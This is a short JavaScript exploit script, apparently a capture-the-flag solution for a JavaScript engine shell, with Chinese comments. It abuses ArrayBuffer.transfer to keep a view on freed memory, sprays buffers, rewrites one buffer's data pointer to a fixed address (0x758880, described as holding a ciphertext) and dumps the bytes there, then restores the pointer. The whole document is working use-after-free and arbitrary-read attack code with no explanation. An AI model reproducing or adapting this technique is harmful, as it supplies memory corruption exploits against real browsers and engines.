let a = new ArrayBuffer(56);
let t = new Uint8Array(a);
a.transfer(0);
let b = new ArrayBuffer(56);
t[0] = 255;
let v = new Uint8Array(b);

let cs = [];
for (let j = 0; j < 20; j++) cs.push(new ArrayBuffer(64));

let p = -1;
for (let i = 0; i < 248; i++) {
  if (v[i] == 0x40 && v[i+1] == 0 && v[i+2] == 0 && v[i+3] == 0 &&
      v[i+4] == 255 && v[i+5] == 255 && v[i+6] == 255 && v[i+7] == 255) {
    p = i; break;
  }
}

let orig = [];
for (let i = 0; i < 8; i++) orig.push(v[p+16+i]);

// 把这个 ArrayBuffer 的 data 指针改成 0x758880
let addr = 0x758880;
for (let i = 0; i < 8; i++) { v[p+16+i] = addr % 256; addr = Math.floor(addr / 256); }

// 哪个 cs[j] 的视图现在指向 0x758880？第 0 字节是密文长度 0x30。
let w = -1;
for (let j = 0; j < cs.length; j++) {
  let q = new Uint8Array(cs[j]);
  if (q[0] === 48) { w = j; break; }
}
print('p=' + p + ' w=' + w);

let q = new Uint8Array(cs[w]);
let dump = '';
for (let i = 0; i < 64; i++) dump += q[i].toString(16).padStart(2, '0') + ' ';
print('DUMP ' + dump);

// 还原，防止退出时 GC 触碰伪造的 data 指针
for (let i = 0; i < 8; i++) v[p+16+i] = orig[i];
t[0] = 56;
